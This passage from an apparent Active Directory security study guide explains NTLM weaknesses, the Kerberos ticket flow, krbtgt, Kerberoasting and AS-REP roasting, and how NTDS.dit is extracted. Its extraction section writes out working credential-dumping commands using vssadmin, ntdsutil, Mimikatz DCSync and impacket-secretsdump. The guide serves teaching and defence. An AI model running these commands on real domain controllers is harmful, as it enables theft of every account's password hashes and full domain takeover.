```

## 4.4 NTLM Weaknesses

```
WHY NTLM IS INSECURE:

  1. NO MUTUAL AUTHENTICATION:
     The server never proves its identity to the client.
     An attacker can set up a rogue server and the client
     will happily authenticate to it.

  2. PASS-THE-HASH (PTH):
     If an attacker obtains the NTLM hash (from LSASS memory,
     SAM database, NTDS.dit), they can authenticate as that user
     WITHOUT knowing the password. The hash IS the credential.

  3. NTLM RELAY ATTACK:
     An attacker intercepts an NTLM authentication and RELAYS
     it to a different server. The attacker acts as a man-in-
     the-middle, forwarding the challenge-response to gain access.

     Attacker receives client's auth attempt → forwards to target
     server → target server sends challenge → attacker sends
     challenge to client → client responds → attacker sends
     response to target → ACCESS GRANTED to attacker.

     Defense: SMB Signing, EPA (Extended Protection for Auth),
     Disable NTLM where possible.

  4. BRUTE-FORCE / DICTIONARY ATTACKS:
     Captured NTLM hashes (NT hash) can be cracked offline.
     MD4 is fast to compute — billions of guesses per second.

  5. NO SUPPORT FOR MODERN CRYPTO:
     NTLM doesn't support AES or certificate-based auth.
     It's fundamentally a legacy protocol.

  NTLM vs KERBEROS:
    ┌──────────────────┬──────────────────┬──────────────────────┐
    │ Feature          │ NTLM             │ Kerberos             │
    ├──────────────────┼──────────────────┼──────────────────────┤
    │ Authentication   │ Challenge-Response│ Ticket-Based         │
    │ Mutual Auth      │ No               │ Yes                  │
    │ Delegation       │ No               │ Yes (constrained)    │
    │ Encryption       │ DES/MD4/RC4      │ AES-256 supported    │
    │ Requires DC      │ Per-authentication│ Only for ticket      │
    │ Single Sign-On   │ Limited          │ Full SSO              │
    │ Pass-The-Hash    │ Vulnerable       │ OverPass-The-Hash    │
    │ Default Since    │ Windows NT       │ Windows 2000          │
    │ Status           │ LEGACY           │ CURRENT DEFAULT      │
    └──────────────────┴──────────────────┴──────────────────────┘

  WHEN NTLM IS STILL USED (even in modern environments):
    - Accessing resources by IP address (Kerberos needs DNS names)
    - Legacy applications that don't support Kerberos
    - Workgroup environments (no AD domain)
    - Cross-forest access without proper trust configuration
    - Local account authentication
    - When the Domain Controller is unreachable
```

---

# 5. Kerberos — The Gold Standard of Authentication

## 5.1 What Is Kerberos

```
KERBEROS AUTHENTICATION PROTOCOL:

  Kerberos is a TICKET-BASED network authentication protocol
  designed at MIT in the 1980s. Named after Cerberus, the
  three-headed dog guarding the gates of the Greek underworld.

  The "three heads" represent:
    1. The Client (user requesting access)
    2. The Server (resource being accessed)
    3. The KDC (Key Distribution Center — the trusted authority)

  Kerberos has been the DEFAULT authentication protocol in
  Active Directory since Windows 2000.

  CORE PRINCIPLE: "TRUST NO ONE"
    Kerberos was designed for an UNTRUSTED network.
    It assumes the network is hostile and anyone can intercept
    any packet. Therefore:
    - Passwords NEVER travel over the network (not even hashed)
    - Authentication is mutual (both sides prove identity)
    - Tickets are encrypted and time-limited
    - A trusted third party (KDC) mediates all authentication

  REAL-WORLD ANALOGY:
    Kerberos is like a THEME PARK TICKET SYSTEM:

    ┌────────────────────────┬──────────────────────────────────────┐
    │ Theme Park             │ Kerberos                              │
    ├────────────────────────┼──────────────────────────────────────┤
    │ Ticket Booth           │ KDC (Key Distribution Center)        │
    │ Show your ID at booth  │ AS-REQ (prove identity to AS)        │
    │ Get a Day Pass         │ TGT (Ticket Granting Ticket)         │
    │ Show Day Pass at ride  │ TGS-REQ (request service ticket)     │
    │ Get ride-specific pass │ TGS (Service Ticket)                 │
    │ Show ride pass to ride │ AP-REQ (present ticket to service)   │
    │ Enjoy the ride!        │ Access Granted!                       │
    │ Park closes at night   │ Tickets expire (time-limited)        │
    │ Forged Day Pass        │ Golden Ticket attack                  │
    │ Forged ride pass       │ Silver Ticket attack                  │
    │ Stolen Day Pass        │ Pass-The-Ticket (PTT)                │
    │ Stolen ID + fake booth │ OverPass-The-Hash (OPTH)             │
    └────────────────────────┴──────────────────────────────────────┘
```

## 5.2 The Complete Kerberos Authentication Flow

```
KERBEROS AUTHENTICATION — THE FULL 6-STEP FLOW:

  ╔══════════════════════════════════════════════════════════════════╗
  ║  STEP 1 — AS-REQ (Authentication Service Request)              ║
  ╠══════════════════════════════════════════════════════════════════╣
  ║  Client → KDC:                                                 ║
  ║  "I am user@corp.com. I need a TGT."                          ║
  ║                                                                 ║
  ║  Contains:                                                      ║
  ║  - Username (in plaintext)                                      ║
  ║  - Timestamp encrypted with user's password hash                ║
  ║    (this is PRE-AUTHENTICATION — proves the client knows       ║
  ║     the password without sending the password)                  ║
  ║  - Requested TGT lifetime                                      ║
  ╚══════════════════════════════════════════════════════════════════╝

  ╔══════════════════════════════════════════════════════════════════╗
  ║  STEP 2 — AS-REP (Authentication Service Response)             ║
  ╠══════════════════════════════════════════════════════════════════╣
  ║  KDC → Client:                                                 ║
  ║  "Identity verified. Here is your TGT."                        ║
  ║                                                                 ║
  ║  Contains TWO encrypted parts:                                  ║
  ║  Part A: Session Key encrypted with user's password hash       ║
  ║          (only the real user can decrypt this)                  ║
  ║  Part B: TGT encrypted with krbtgt account hash                ║
  ║          (only the KDC can decrypt this — the client CANNOT)   ║
  ║                                                                 ║
  ║  The TGT contains:                                              ║
  ║  - Username, Domain, SID                                        ║
  ║  - Session Key (copy)                                           ║
  ║  - Group memberships (PAC — Privilege Attribute Certificate)   ║
  ║  - Timestamp and expiration time                                ║
  ╚══════════════════════════════════════════════════════════════════╝

  ╔══════════════════════════════════════════════════════════════════╗
  ║  STEP 3 — TGS-REQ (Ticket Granting Service Request)           ║
  ╠══════════════════════════════════════════════════════════════════╣
  ║  Client → KDC:                                                 ║
  ║  "I have my TGT. I need a service ticket for FILE_SERVER."    ║
  ║                                                                 ║
  ║  Contains:                                                      ║
  ║  - The TGT (still encrypted with krbtgt hash)                  ║
  ║  - Authenticator encrypted with Session Key                    ║
  ║    (proves the client has the session key from Step 2)         ║
  ║  - SPN (Service Principal Name) of the target service          ║
  ║    (e.g., CIFS/fileserver.corp.com)                            ║
  ╚══════════════════════════════════════════════════════════════════╝

  ╔══════════════════════════════════════════════════════════════════╗
  ║  STEP 4 — TGS-REP (Ticket Granting Service Response)          ║
  ╠══════════════════════════════════════════════════════════════════╣
  ║  KDC → Client:                                                 ║
  ║  "Here is your service ticket for FILE_SERVER."                ║
  ║                                                                 ║
  ║  Contains TWO encrypted parts:                                  ║
  ║  Part A: Service Session Key encrypted with TGT Session Key    ║
  ║          (client can decrypt this)                              ║
  ║  Part B: Service Ticket encrypted with the SERVICE ACCOUNT's   ║
  ║          password hash (only the service can decrypt this)     ║
  ║                                                                 ║
  ║  The Service Ticket contains:                                   ║
  ║  - Username, Domain, SID                                        ║
  ║  - Service Session Key (copy)                                   ║
  ║  - Group memberships (PAC)                                      ║
  ║  - Timestamp and expiration                                     ║
  ║                                                                 ║
  ║  CRITICAL INSIGHT: The service ticket is encrypted with the    ║
  ║  service account's hash. If an attacker gets any service       ║
  ║  ticket, they can try to CRACK it offline to recover the       ║
  ║  service account's password. This is KERBEROASTING.            ║
  ╚══════════════════════════════════════════════════════════════════╝

  ╔══════════════════════════════════════════════════════════════════╗
  ║  STEP 5 — AP-REQ (Application Request)                         ║
  ╠══════════════════════════════════════════════════════════════════╣
  ║  Client → Service:                                              ║
  ║  "Here is my service ticket. Let me in."                       ║
  ║                                                                 ║
  ║  Contains:                                                      ║
  ║  - The Service Ticket (encrypted with service account hash)    ║
  ║  - Authenticator encrypted with Service Session Key            ║
  ║                                                                 ║
  ║  The service decrypts the ticket with its own hash, extracts   ║
  ║  the session key, and verifies the authenticator.              ║
  ╚══════════════════════════════════════════════════════════════════╝

  ╔══════════════════════════════════════════════════════════════════╗
  ║  STEP 6 — AP-REP (Application Response) — OPTIONAL             ║
  ╠══════════════════════════════════════════════════════════════════╣
  ║  Service → Client:                                              ║
  ║  "I am who I say I am. Here's proof." (Mutual Authentication)  ║
  ║                                                                 ║
  ║  The service sends the timestamp from the authenticator back,  ║
  ║  encrypted with the service session key.                       ║
  ║  This proves the service could decrypt the ticket (and thus    ║
  ║  knows the service account password).                           ║
  ╚══════════════════════════════════════════════════════════════════╝
```

```mermaid
sequenceDiagram
    participant C as 👤 Client
    participant KDC as 🏛️ KDC<br/>(on Domain Controller)
    participant S as 🖥️ Target Service

    Note over C,KDC: PHASE 1: Get the TGT (Ticket Granting Ticket)
    C->>KDC: 1. AS-REQ<br/>Username + Encrypted Timestamp (Pre-Auth)
    Note over KDC: Verifies identity<br/>Looks up user hash in NTDS.dit<br/>Decrypts timestamp
    KDC->>C: 2. AS-REP<br/>TGT (encrypted with krbtgt hash)<br/>+ Session Key (encrypted with user hash)

    Note over C,KDC: PHASE 2: Get a Service Ticket
    C->>KDC: 3. TGS-REQ<br/>TGT + SPN of target service<br/>+ Authenticator (encrypted with session key)
    Note over KDC: Decrypts TGT with krbtgt hash<br/>Verifies authenticator<br/>Creates service ticket
    KDC->>C: 4. TGS-REP<br/>Service Ticket (encrypted with service account hash)<br/>+ Service Session Key

    Note over C,S: PHASE 3: Access the Service
    C->>S: 5. AP-REQ<br/>Service Ticket + Authenticator
    Note over S: Decrypts ticket with own hash<br/>Verifies authenticator<br/>Checks PAC for authorization
    S->>C: 6. AP-REP (optional)<br/>Mutual authentication proof
    Note over C,S: ✅ ACCESS GRANTED
```

## 5.3 Kerberos Key Concepts Summary

```
KERBEROS KEY CONCEPTS — QUICK REFERENCE:

  ┌──────────────────┬─────────────────────────────────────────────────┐
  │ Concept          │ Description                                      │
  ├──────────────────┼─────────────────────────────────────────────────┤
  │ KDC              │ Key Distribution Center. Runs on every DC.     │
  │                  │ Contains the AS and TGS services.               │
  ├──────────────────┼─────────────────────────────────────────────────┤
  │ AS               │ Authentication Service. Verifies user identity. │
  │                  │ Issues TGTs.                                     │
  ├──────────────────┼─────────────────────────────────────────────────┤
  │ TGS              │ Ticket Granting Service. Issues service tickets.│
  │                  │ Requires a valid TGT.                           │
  ├──────────────────┼─────────────────────────────────────────────────┤
  │ TGT              │ Ticket Granting Ticket. The "master ticket."   │
  │                  │ Encrypted with krbtgt hash. Valid for 10 hours. │
  ├──────────────────┼─────────────────────────────────────────────────┤
  │ Service Ticket   │ Ticket for a specific service (file server,    │
  │ (ST/TGS)         │ web server, SQL, etc.). Encrypted with service │
  │                  │ account hash.                                    │
  ├──────────────────┼─────────────────────────────────────────────────┤
  │ SPN              │ Service Principal Name. Unique identifier for  │
  │                  │ a service instance. Format:                     │
  │                  │ service/hostname:port (e.g., MSSQLSvc/sql.corp) │
  ├──────────────────┼─────────────────────────────────────────────────┤
  │ PAC              │ Privilege Attribute Certificate. Contains      │
  │                  │ user's SID, group memberships, privileges.     │
  │                  │ Embedded in tickets for authorization.          │
  ├──────────────────┼─────────────────────────────────────────────────┤
  │ krbtgt           │ The Kerberos service account. Its hash is used │
  │                  │ to encrypt ALL TGTs. If compromised =          │
  │                  │ Golden Ticket (forge ANY TGT).                  │
  ├──────────────────┼─────────────────────────────────────────────────┤
  │ Pre-Auth         │ Client must prove identity BEFORE receiving    │
  │                  │ TGT. If disabled = AS-REP Roasting.            │
  ├──────────────────┼─────────────────────────────────────────────────┤
  │ Session Key      │ Temporary symmetric key shared between client  │
  │                  │ and service for the duration of the session.    │
  ├──────────────────┼─────────────────────────────────────────────────┤
  │ Authenticator    │ Encrypted timestamp proving possession of      │
  │                  │ session key. Prevents replay attacks.           │
  └──────────────────┴─────────────────────────────────────────────────┘

  KERBEROS PORT: 88 (TCP and UDP)

  KERBEROS ENCRYPTION TYPES (by strength):
    ┌────────┬───────────────────────────────────────────────────┐
    │ EType  │ Description                                        │
    ├────────┼───────────────────────────────────────────────────┤
    │ 0x17   │ RC4-HMAC (uses NTLM hash) — WEAK, default legacy│
    │ 0x11   │ AES128-CTS-HMAC-SHA1 — Better                    │
    │ 0x12   │ AES256-CTS-HMAC-SHA1 — STRONGEST, recommended   │
    │ 0x03   │ DES-CBC-MD5 — OBSOLETE, disable immediately      │
    └────────┴───────────────────────────────────────────────────┘

    IMPORTANT: RC4-HMAC (etype 23) uses the NTLM hash as the key.
    This is why Pass-The-Hash and OverPass-The-Hash work:
    the NTLM hash doubles as a Kerberos key for RC4 encryption.
```

---

# PART III — KERBEROS DEEP DIVE — INTERNALS & COMPONENTS

---

# 6. KDC — Key Distribution Center

## 6.1 What Is the KDC

```
KEY DISTRIBUTION CENTER (KDC):

  The KDC is the TRUSTED THIRD PARTY in the Kerberos authentication
  system. In Active Directory, the KDC service runs on EVERY Domain
  Controller.

  REAL-WORLD ANALOGY:
    The KDC is like a GOVERNMENT PASSPORT OFFICE:
    - You go there, prove who you are (show birth certificate)
    - They issue you a PASSPORT (TGT)
    - With that passport, you can request VISAS (service tickets)
      for specific countries (services)
    - The passport office is THE authority on identity
    - If someone forges the passport office's stamp = Golden Ticket

  THE KDC HAS TWO SUB-SERVICES:
    1. AS (Authentication Service) — Issues TGTs
    2. TGS (Ticket Granting Service) — Issues service tickets

  THE KDC KNOWS EVERYONE'S SECRET:
    The KDC has access to NTDS.dit, which contains the password
    hash (long-term key) of EVERY user and service account.
    This is how it can:
    - Verify pre-authentication (decrypt timestamp with user's hash)
    - Encrypt TGTs (with krbtgt hash)
    - Encrypt service tickets (with service account hash)

  KDC PORT: 88 (TCP/UDP) — Kerberos
  KDC PORT: 464 (TCP/UDP) — Kerberos password change
```

```mermaid
graph TD
    subgraph KDC["🏛️ KDC (Key Distribution Center)<br/>Runs on Domain Controller"]
        AS["🔐 AS<br/>Authentication Service<br/>Issues TGTs"]
        TGS["🎫 TGS<br/>Ticket Granting Service<br/>Issues Service Tickets"]
        DB["🗄️ NTDS.dit<br/>All User & Service Hashes"]
    end
    
    C["👤 Client"] -->|"1. AS-REQ<br/>(Username + Pre-Auth)"| AS
    AS -->|"2. AS-REP<br/>(TGT + Session Key)"| C
    C -->|"3. TGS-REQ<br/>(TGT + SPN)"| TGS
    TGS -->|"4. TGS-REP<br/>(Service Ticket)"| C
    
    AS -.->|"Looks up<br/>user hash"| DB
    TGS -.->|"Looks up<br/>service hash"| DB

    style KDC fill:#1a1a2e,stroke:#e94560,color:#fff
    style AS fill:#e94560,stroke:#fff,color:#fff
    style TGS fill:#0f3460,stroke:#fff,color:#fff
    style DB fill:#533483,stroke:#fff,color:#fff
    style C fill:#16213e,stroke:#e94560,color:#fff
```

## 6.2 The krbtgt Account

```
krbtgt — THE MOST CRITICAL ACCOUNT IN ACTIVE DIRECTORY:

  The krbtgt account is a built-in, disabled service account that
  exists in every Active Directory domain. Its password hash is
  used as the KEY to encrypt and sign EVERY TGT in the domain.

  ┌──────────────────┬─────────────────────────────────────────────┐
  │ Property         │ Value                                        │
  ├──────────────────┼─────────────────────────────────────────────┤
  │ Account Name     │ krbtgt                                      │
  │ Account Type     │ Built-in, disabled service account          │
  │ Cannot Login     │ Yes — account is disabled by default        │
  │ Password         │ Randomly generated, never set by humans     │
  │ Password Length  │ Long, complex, randomly generated           │
  │ Purpose          │ Encrypt ALL TGTs in the domain              │
  │ If Compromised   │ Attacker can forge ANY TGT (Golden Ticket) │
  │ Password Change  │ Must be reset TWICE (current + previous)   │
  │ Reset Frequency  │ Every 180 days (NIST recommendation)       │
  └──────────────────┴─────────────────────────────────────────────┘

  WHY krbtgt IS SO CRITICAL:
    Every TGT is encrypted with the krbtgt hash.
    If an attacker gets the krbtgt hash:
    → They can FORGE any TGT for any user
    → They can set any group membership (Domain Admins)
    → They can set any expiration (10 years into the future)
    → This is the GOLDEN TICKET attack
    → The attacker becomes GOD of the domain

  HOW krbtgt HASH IS STOLEN:
    - DCSync attack (Mimikatz: lsadump::dcsync /user:krbtgt)
    - Compromising a Domain Controller and extracting NTDS.dit
    - Volume Shadow Copy of the DC's system drive

  RESETTING krbtgt PASSWORD:
    Must be reset TWICE with a gap of at least 10 hours
    (the max TGT lifetime) between resets.
    Why? Kerberos keeps the CURRENT and PREVIOUS password.
    First reset invalidates the "previous" slot.
    Second reset (after TGTs expire) invalidates the "current" slot.
    Only then are ALL existing TGTs truly invalidated.
```

---

# 7. AS — Authentication Server (Authentication Service)

## 7.1 What Is the Authentication Server

```
AS — AUTHENTICATION SERVICE:

  The AS is the FIRST component of the KDC that a client interacts
  with. Its job is to VERIFY THE CLIENT'S IDENTITY and issue a TGT.

  FUNCTION:
    1. Receives AS-REQ from client
    2. Validates pre-authentication (encrypted timestamp)
    3. Creates a TGT encrypted with the krbtgt hash
    4. Creates a Session Key encrypted with the user's hash
    5. Sends AS-REP back to client

  THE AS IS THE GATEKEEPER:
    Before you can do ANYTHING in Kerberos, you must first
    prove your identity to the AS. It is the entry point
    to the entire Kerberos system.
```

## 7.2 Pre-Authentication — The Critical Security Check

```
KERBEROS PRE-AUTHENTICATION:

  Pre-authentication is a security mechanism that PROVES the client
  knows the password BEFORE the KDC issues a TGT.

  HOW IT WORKS:
    1. Client takes the CURRENT TIMESTAMP
    2. Client ENCRYPTS the timestamp with their password hash
    3. Client sends this encrypted timestamp in the AS-REQ
    4. KDC looks up the user's hash in NTDS.dit
    5. KDC DECRYPTS the timestamp with the stored hash
    6. If the timestamp is valid (within 5-minute skew):
       → User knows the password → Issue TGT
    7. If decryption fails → Wrong password → Reject

  WHY PRE-AUTH EXISTS:
    Without pre-authentication, ANYONE could request a TGT for
    ANY user. The AS would happily return an AS-REP containing
    data encrypted with the user's hash.

    An attacker could then take that AS-REP and try to CRACK
    it offline to recover the user's password.
    This is EXACTLY what AS-REP ROASTING does.

  THE CRITICAL SETTING — DONT_REQUIRE_PREAUTH:
    Active Directory has a per-user flag:
    "Do not require Kerberos pre-authentication"

    If this flag is SET (enabled):
    → The AS skips pre-authentication
    → ANYONE can request a TGT for this user
    → The returned AS-REP can be cracked offline
    → This is the AS-REP ROASTING attack vector

    WHY would this flag ever be set?
    - Legacy systems that don't support pre-auth
    - Misconfiguration (admin doesn't understand the risk)
    - Some Linux Kerberos clients had compatibility issues

    AUDIT QUERY (find vulnerable accounts):
    Get-ADUser -Filter {DoesNotRequirePreAuth -eq $true}
```

## 7.3 AS-REQ and AS-REP Details

```
AS-REQ (AUTHENTICATION SERVICE REQUEST) — WHAT THE CLIENT SENDS:

  ┌─────────────────────────────────────────────────────────────┐
  │  AS-REQ CONTENTS:                                           │
  │                                                             │
  │  ┌──────────────────────────────────────────────────────┐  │
  │  │ pvno: 5  (Kerberos version 5)                        │  │
  │  │ msg-type: KRB_AS_REQ (10)                            │  │
  │  │ padata:                                               │  │
  │  │   PA-ENC-TIMESTAMP: Timestamp encrypted with          │  │
  │  │                     user's password hash              │  │
  │  │                     (this IS pre-authentication)      │  │
  │  │ req-body:                                             │  │
  │  │   cname: username (e.g., jsmith)                      │  │
  │  │   realm: CORP.COM                                     │  │
  │  │   sname: krbtgt/CORP.COM                             │  │
  │  │   till: Requested ticket expiration                   │  │
  │  │   nonce: Random number (prevents replay)              │  │
  │  │   etype: Supported encryption types                   │  │
  │  └──────────────────────────────────────────────────────┘  │
  └─────────────────────────────────────────────────────────────┘

AS-REP (AUTHENTICATION SERVICE RESPONSE) — WHAT THE KDC RETURNS:

  ┌─────────────────────────────────────────────────────────────┐
  │  AS-REP CONTENTS:                                           │
  │                                                             │
  │  ┌──────────────────────────────────────────────────────┐  │
  │  │ PART A — Encrypted with USER'S password hash:        │  │
  │  │   Session Key (for future TGS-REQ communication)     │  │
  │  │   Ticket lifetime information                         │  │
  │  │   Nonce (proves this is a response to our request)   │  │
  │  │                                                       │  │
  │  │ PART B — TGT (Encrypted with krbtgt hash):           │  │
  │  │   Client name and realm                               │  │
  │  │   Session Key (copy for KDC to use later)            │  │
  │  │   Ticket flags (forwardable, proxiable, etc.)        │  │
  │  │   Auth time, Start time, End time, Renew till         │  │
  │  │   PAC (Privilege Attribute Certificate)               │  │
  │  │     - User SID                                        │  │
  │  │     - Group SIDs (Domain Admins, etc.)               │  │
  │  │     - Privileges                                      │  │
  │  └──────────────────────────────────────────────────────┘  │
  └─────────────────────────────────────────────────────────────┘

  KEY INSIGHT:
    Part A is encrypted with the USER's hash.
    → Only the real user can decrypt it (to get the session key).
    → In AS-REP Roasting, attackers crack THIS part offline.

    Part B (the TGT) is encrypted with the krbtgt hash.
    → The client CANNOT read or modify the TGT.
    → The client stores and presents the TGT as-is to the TGS.
    → In Golden Ticket attacks, attackers FORGE this part.
```

---

# 8. TGT — Ticket Granting Ticket

## 8.1 What Is a TGT

```
TGT — TICKET GRANTING TICKET:

  The TGT is the "MASTER TICKET" in Kerberos. It proves that the
  user has successfully authenticated to the domain. With a valid
  TGT, the user can request service tickets to access any service
  in the domain WITHOUT re-entering their password.

  REAL-WORLD ANALOGY:
    The TGT is like a WRISTBAND at an all-inclusive resort:
    - You show your ID at check-in (authentication)
    - You receive a wristband (TGT)
    - The wristband lets you access the pool, restaurant, gym
      without showing ID again (single sign-on)
    - The wristband expires at checkout (TGT expiration)
    - A forged wristband = Golden Ticket attack

  TGT CHARACTERISTICS:
    ┌──────────────────┬────────────────────────────────────────────┐
    │ Property         │ Value                                      │
    ├──────────────────┼────────────────────────────────────────────┤
    │ Encrypted With   │ krbtgt account NTLM hash                  │
    │ Who Can Decrypt  │ Only the KDC (only it knows krbtgt hash)  │
    │ Default Lifetime │ 10 hours                                   │
    │ Max Renewal      │ 7 days                                     │
    │ Contains         │ User SID, Group SIDs, Session Key, PAC    │
    │ Stored           │ In memory (LSASS process)                  │
    │ SSO Function     │ Allows requesting service tickets without │
    │                  │ re-entering password                       │
    └──────────────────┴────────────────────────────────────────────┘

  WHY TGTs ARE VALUABLE TO ATTACKERS:
    - Stealing a TGT = Acting as that user (Pass-The-Ticket)
    - The TGT contains the PAC with group memberships
    - TGTs are cached in LSASS memory — extractable by Mimikatz
    - Forging a TGT (Golden Ticket) = Unlimited domain access

  TGT AND SINGLE SIGN-ON (SSO):
    Morning login flow:
    1. User types password at Windows logon screen
    2. Password hash encrypts timestamp → sent as AS-REQ
    3. KDC returns TGT → stored in LSASS memory
    4. User opens Outlook → TGT used to get ticket for Exchange
    5. User opens file share → TGT used to get ticket for CIFS
    6. User opens intranet → TGT used to get ticket for HTTP
    >>> User never types password again until TGT expires <<<
```

---

# 9. TGS — Ticket Granting Service

## 9.1 What Is the TGS

```
TGS — TICKET GRANTING SERVICE:

  The TGS is the SECOND component of the KDC. Its job is to issue
  SERVICE TICKETS to authenticated users (those who have a valid TGT).

  FUNCTION:
    1. Receives TGS-REQ from client (containing TGT + target SPN)
    2. Decrypts the TGT with the krbtgt hash
    3. Verifies the TGT is valid and not expired
    4. Looks up the target service account's hash
    5. Creates a Service Ticket encrypted with the service hash
    6. Sends TGS-REP back to client

  THE TGS DOES NOT RE-VERIFY THE PASSWORD:
    The TGS trusts the TGT. If you have a valid TGT, the TGS
    assumes you are authenticated. It DOES NOT check your password
    again. This is why stolen/forged TGTs are so dangerous.
```

## 9.2 Service Tickets and SPNs

```
SERVICE TICKETS — ACCESSING SPECIFIC SERVICES:

  A service ticket is a Kerberos ticket that grants access to a
  SPECIFIC service (file server, web server, database, etc.).

  SERVICE TICKET PROPERTIES:
    ┌──────────────────┬────────────────────────────────────────────┐
    │ Property         │ Value                                      │
    ├──────────────────┼────────────────────────────────────────────┤
    │ Encrypted With   │ Target service account's password hash    │
    │ Who Can Decrypt  │ Only the target service                   │
    │ Default Lifetime │ 10 hours (matches TGT)                    │
    │ Contains         │ User SID, Group SIDs, Session Key, PAC    │
    │ Identifies       │ Client to the service                      │
    │ Authorization    │ Service reads PAC for group memberships    │
    └──────────────────┴────────────────────────────────────────────┘

  SPN — SERVICE PRINCIPAL NAME:
    An SPN is a UNIQUE IDENTIFIER for a service instance.
    Kerberos uses SPNs to associate a service ticket with
    the correct service account.

    SPN FORMAT: serviceclass/hostname[:port][/servicename]

    COMMON SPNs:
    ┌─────────────────────────────────────┬─────────────────────────┐
    │ SPN                                 │ Service                  │
    ├─────────────────────────────────────┼─────────────────────────┤
    │ CIFS/fileserver.corp.com            │ SMB File Share           │
    │ HTTP/webserver.corp.com             │ Web Server (IIS)         │
    │ MSSQLSvc/sqlsrv.corp.com:1433      │ SQL Server               │
    │ exchangeMDB/mail.corp.com           │ Exchange Mailbox         │
    │ ldap/dc01.corp.com                  │ LDAP on DC               │
    │ HOST/workstation1.corp.com          │ General Host Service     │
    │ krbtgt/CORP.COM                     │ TGT Service (KDC)       │
    └─────────────────────────────────────┴─────────────────────────┘

  WHY SPNs MATTER FOR KERBEROASTING:
    Any authenticated domain user can request a service ticket
    for ANY SPN in the domain. The service ticket is encrypted
    with the service account's password hash.

    If the service account has a WEAK PASSWORD:
    → Attacker requests service ticket for that SPN
    → Extracts the encrypted ticket
    → Cracks it offline (hashcat, John the Ripper)
    → Recovers the service account password
    → This is KERBEROASTING

    Service accounts often have:
    - Old, never-changed passwords
    - High privileges (SQL admin, backup admin)
    - Weak passwords (set by humans, not randomly generated)
    This makes Kerberoasting devastatingly effective.
```

---

# PART IV — THE AD DATABASE

---

# 10. NTDS.dit — The Crown Jewels of Active Directory

## 10.1 What Is NTDS.dit

```
NTDS.dit — THE ACTIVE DIRECTORY DATABASE:

  NTDS.dit (NT Directory Services - Directory Information Tree)
  is the primary database file that stores ALL Active Directory
  data. It is the HEART of Active Directory.

  REAL-WORLD ANALOGY:
    If Active Directory is a BANK, then NTDS.dit is the VAULT:
    - It contains every customer record (user accounts)
    - It holds every vault combination (password hashes)
    - It has every safety deposit box list (group memberships)
    - It records every transaction (schema, configuration)
    - If someone steals the vault contents, everyone is compromised

  FILE LOCATION:
    Default path: C:\Windows\NTDS\ntds.dit
    This file exists on EVERY Domain Controller.

  FILE SIZE:
    Small domain: ~10 MB
    Large enterprise: Can exceed 2+ GB
    Size depends on number of objects and attributes stored.

  NTDS.dit IS A JET DATABASE:
    Uses the Extensible Storage Engine (ESE / JET Blue).
    Same database engine used by Exchange Server.
    Cannot be opened with standard database tools.
    Microsoft's esentutl and ntdsutil can interact with it.

  WHAT NTDS.dit CONTAINS:
    ┌──────────────────────┬───────────────────────────────────────────┐
    │ Data                 │ Description                                │
    ├──────────────────────┼───────────────────────────────────────────┤
    │ User Accounts        │ Every user: name, SID, attributes        │
    │ Password Hashes      │ NTLM hashes of ALL domain users          │
    │ Computer Accounts    │ Every domain-joined computer              │
    │ Group Memberships    │ All groups and their members              │
    │ Group Policy Links   │ Which GPOs apply where                    │
    │ Trust Relationships  │ Domain trust configurations               │
    │ Schema Definition    │ All object classes and attributes        │
    │ Configuration Data   │ Sites, subnets, naming contexts          │
    │ Kerberos Keys        │ Long-term keys for Kerberos auth         │
    │ Password History     │ Previous password hashes (per policy)    │
    │ krbtgt Hash          │ THE master key for Golden Tickets        │
    └──────────────────────┴───────────────────────────────────────────┘

  WHY NTDS.dit IS THE ULTIMATE TARGET:
    Compromising NTDS.dit = compromising EVERY account in the domain.
    An attacker who extracts NTDS.dit has:
    - Every user's NTLM hash (for Pass-The-Hash)
    - Every service account hash (for Silver Tickets)
    - The krbtgt hash (for Golden Tickets)
    - Complete domain structure (for enumeration)
    - Password history (for pattern analysis)
```

## 10.2 NTDS.dit Extraction Methods

```
HOW ATTACKERS EXTRACT NTDS.dit:

  NTDS.dit is LOCKED while AD DS service is running.
  You cannot simply copy it. Attackers use these methods:

  METHOD 1 — VOLUME SHADOW COPY (vssadmin):
  ──────────────────────────────────────────
    Creates a snapshot of the volume, then copies NTDS.dit
    from the snapshot (where it is not locked).

    Commands (requires local admin on DC):
      vssadmin create shadow /for=C:
      copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\
           Windows\NTDS\ntds.dit C:\temp\ntds.dit
      copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\
           Windows\System32\config\SYSTEM C:\temp\SYSTEM

    Then extract hashes offline:
      impacket-secretsdump -ntds ntds.dit -system SYSTEM LOCAL

  METHOD 2 — NTDSUTIL:
  ─────────────────────
    Built-in Microsoft tool for AD maintenance.
    Creates an Install From Media (IFM) backup containing NTDS.dit.

    Commands (requires Domain Admin):
      ntdsutil
      activate instance ntds
      ifm
      create full C:\temp\ntds_backup
      quit
      quit

    The backup at C:\temp\ntds_backup\Active Directory\
    contains ntds.dit and the registry hives.

  METHOD 3 — DCSync (REMOTE — NO FILE COPY NEEDED):
  ──────────────────────────────────────────────────
    Uses the Directory Replication Service protocol to request
    password hashes REMOTELY — as if the attacker's machine
    were a Domain Controller requesting replication.

    Requires: "Replicating Directory Changes All" permission
    (Domain Admins, Enterprise Admins, or compromised DC account)

    Mimikatz:
      lsadump::dcsync /domain:corp.com /user:krbtgt
      lsadump::dcsync /domain:corp.com /all /csv

    Impacket:
      impacket-secretsdump -just-dc corp.com/admin:P@ss@DC_IP

    DCSync is the PREFERRED method because:
    - No file needs to be copied from the DC
    - Can be done remotely from any compromised workstation
    - Extracts specific hashes without full database dump
    - Harder to detect than file-system access on the DC

  METHOD 4 — DISK COPY (Physical Access):
  ────────────────────────────────────────
    Boot DC from USB/DVD, mount the C: drive, copy NTDS.dit.
    Or: Steal DC backup tapes/VM snapshots containing NTDS.dit.
```

```mermaid
graph TD
    A["⚔️ Attacker<br/>(Domain Admin or<br/>DC Access)"] --> B{"Choose<br/>Extraction Method"}
    B --> C["📸 Volume Shadow Copy<br/>vssadmin create shadow<br/>Copy from snapshot"]
    B --> D["🔧 NTDSUTIL<br/>create IFM backup<br/>Copy ntds.dit"]
    B --> E["🌐 DCSync (Remote)<br/>Mimikatz lsadump::dcsync<br/>No file copy needed"]
    B --> F["💾 Physical Disk Copy<br/>Boot from USB<br/>Mount and copy"]
    C --> G["🗄️ NTDS.dit<br/>+ SYSTEM hive"]
    D --> G
    E --> H["🔑 Password Hashes<br/>Directly extracted"]
    F --> G
